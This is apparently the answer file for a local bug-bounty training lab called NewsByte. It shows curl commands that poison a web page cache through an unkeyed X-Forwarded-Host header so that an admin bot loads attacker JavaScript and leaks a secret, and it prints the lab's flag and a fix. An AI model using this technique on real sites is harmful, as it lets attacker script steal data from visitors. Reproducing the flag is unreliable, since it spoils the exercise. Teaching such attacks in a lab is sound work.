# NewsByte — Solution

> Locked until every bug is found (or you give up). Unlock with
> `bountylab solution newsbyte`.

Start with `bountylab start newsbyte` and open `http://127.0.0.1:18097`.

---

## 1. `cache-poisoning-host` (critical, CWE-525, 600 points)

**Root cause:** the page cache is keyed by `req.path` only, while the HTML
contains absolute URLs built from `X-Forwarded-Host` (canonical, og:url and
the analytics `<script src>`). Poison the cached page once and every later
visitor - including the admin bot - gets your script.

1. Poison the homepage (note `X-Cache: MISS` on the first request):

```powershell
curl.exe -s -D - -o NUL http://127.0.0.1:18097/ -H "X-Forwarded-Host: 127.0.0.1:18097/evil" | Select-String "X-Cache"
```

2. Confirm it's cached and poisoned:

```powershell
curl.exe -s http://127.0.0.1:18097/ | Select-String "analytics.js"
curl.exe -s http://127.0.0.1:18097/debug/cache
```

The script src is now `http://127.0.0.1:18097/evil/static/analytics.js`, which
serves attacker JavaScript.

3. Make the admin bot load the homepage:

```powershell
curl.exe -s -X POST http://127.0.0.1:18097/api/report -H "Content-Type: application/json" -d "{}"
```

4. The poisoned script runs in the admin's browser and posts its secret:

```powershell
curl.exe -s http://127.0.0.1:18097/api/exfil
```

```
FLAG(c4ch3_p01s0n1ng_1nj3cts_th3_p4g3)
```

**Fix:** include every header you reflect in the cache key (or never reflect
unkeyed headers), normalize Host to a configured value, and use
`Vary` correctly.

---

## Flags

Submit with `bountylab submit newsbyte "<flag>"`.
